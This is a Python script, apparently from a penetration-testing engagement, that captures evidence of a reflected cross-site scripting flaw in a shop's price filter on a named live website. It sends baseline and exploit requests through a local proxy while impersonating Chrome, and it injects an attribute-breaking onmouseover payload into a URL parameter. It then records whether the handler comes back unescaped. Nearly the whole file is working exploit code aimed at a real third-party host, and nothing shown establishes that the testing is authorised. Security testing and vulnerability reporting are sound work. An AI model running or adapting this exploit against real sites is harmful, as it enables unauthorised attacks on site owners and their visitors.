#!/usr/bin/env python3
"""Capture the bounded evidence pair for the confirmed reflected XSS.

Baseline and exploit differ only in the tested parameter value, same method,
same host. The sink markup is extracted for both, full bodies are not stored.
"""
import datetime
import os
import re
import time
import urllib.parse

from curl_cffi import requests as cr

PROXY = "http://127.0.0.1:9059"
BASE = "https://wondertech.ua/cables"
PARAM = "extra_fields_sl[export_43][min]"
FIELD_ID = "ch_slider_from_export_43"
RAW = '11/2011"onmouseover=document.body.dataset.pwned=1 x="'
OUTDIR = "/root/engagements/wondertech.ua/evidence"


def fetch(url, tries=4):
    last = ""
    for attempt in range(tries):
        try:
            r = cr.get(url, impersonate="chrome124",
                       proxies={"http": PROXY, "https": PROXY},
                       timeout=45, allow_redirects=False)
            return r.status_code, r.content or b"", r.headers, ""
        except Exception as exc:
            last = "%s: %s" % (type(exc).__name__, str(exc)[:110])
            time.sleep(2 + 2 * attempt)
    return 0, b"", {}, last


def sink(html):
    m = re.search(r'<input[^>]*id="%s"[^>]*>' % FIELD_ID, html)
    return re.sub(r"\s+", " ", m.group(0)) if m else "(field not found)"


os.makedirs(OUTDIR, exist_ok=True)
now = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

cases = [
    ("baseline", BASE),
    ("exploit_raw", "%s?%s=%s" % (BASE, PARAM, RAW)),
    ("exploit_encoded", "%s?%s=%s" % (BASE, PARAM, urllib.parse.quote(RAW, safe="/"))),
]

report = ["# Reflected XSS in the JSHOPPING price filter - captured evidence",
          "# captured: %s (UTC)" % now,
          "# host: wondertech.ua   method: GET   auth: none", ""]
results = {}

for label, url in cases:
    status, body, headers, err = fetch(url)
    html = body.decode("utf-8", "replace")
    tag = sink(html)
    results[label] = (url, status, len(body), tag, err)
    report.append("=== %s ===" % label)
    report.append("GET %s HTTP/1.1" % url)
    report.append("Host: wondertech.ua")
    report.append("User-Agent: Mozilla/5.0 ... Chrome/124.0.0.0 Safari/537.36")
    report.append("Accept: text/html,application/xhtml+xml")
    report.append("")
    report.append("HTTP/1.1 %s" % status)
    report.append("Server: %s" % headers.get("server", "-"))
    report.append("Content-Type: %s" % headers.get("content-type", "-"))
    report.append("Content-Length: %d (as received: %d bytes)" % (len(body), len(body)))
    report.append("")
    report.append("sink markup (the field this parameter feeds):")
    report.append(tag)
    if err:
        report.append("ERROR: %s" % err)
    report.append("")

base_tag = results["baseline"][3]
print("baseline : status=%s size=%d" % (results["baseline"][1], results["baseline"][2]))
print("  sink   : %s" % base_tag[:220])
for label in ("exploit_raw", "exploit_encoded"):
    url, status, size, tag, err = results[label]
    injected = "onmouseover=" in tag and "&quot;" not in tag
    print("\n%s : status=%s size=%d%s" % (label, status, size, ("  ERR " + err) if err else ""))
    print("  sink   : %s" % tag[:300])
    print("  injected handler present and unescaped: %s" % injected)

path = os.path.join(OUTDIR, "cables-price-filter-xss.txt")
with open(path, "w", encoding="utf-8") as fh:
    fh.write("\n".join(report) + "\n")
print("\nevidence written: %s (%d bytes)" % (path, os.path.getsize(path)))
